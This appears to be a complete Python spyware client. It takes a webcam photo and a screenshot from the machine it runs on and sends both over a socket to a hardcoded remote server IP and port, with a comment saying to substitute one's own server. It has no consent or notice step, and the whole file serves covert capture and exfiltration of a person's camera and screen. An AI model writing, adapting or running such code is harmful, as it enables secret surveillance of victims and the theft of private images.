import socket
import cv2
import pyautogui
from datetime import datetime
from io import BytesIO

SERVER_IP = "172.24.16.1"  # Replace with your actual server IP
PORT = 9999

def capture_webcam():
    try:
        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        cap.release()
        if ret:
            _, buffer = cv2.imencode('.jpg', frame)
            return buffer.tobytes()
    except Exception as e:
        print("Webcam error:", e)
    return None

def capture_screen():
    try:
        screenshot = pyautogui.screenshot()
        buf = BytesIO()
        screenshot.save(buf, format='JPEG')
        return buf.getvalue()
    except Exception as e:
        print("Screen capture error:", e)
    return None

def send_file(filename, filedata):
    try:
        s = socket.socket()
        s.connect((SERVER_IP, PORT))
        
        header = f"{filename}||{len(filedata)}".encode()
        s.send(header)
        
        ack = s.recv(1024)
        if ack == b'READY':
            s.sendall(filedata)
        s.close()
    except Exception as e:
        print("[-] Failed to send:", e)

def main():
    timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")

    webcam_data = capture_webcam()
    if webcam_data:
        send_file(f"webcam_{timestamp}.jpg", webcam_data)

    screen_data = capture_screen()
    if screen_data:
        send_file(f"screenshot_{timestamp}.jpg", screen_data)

if __name__ == "__main__":
    main()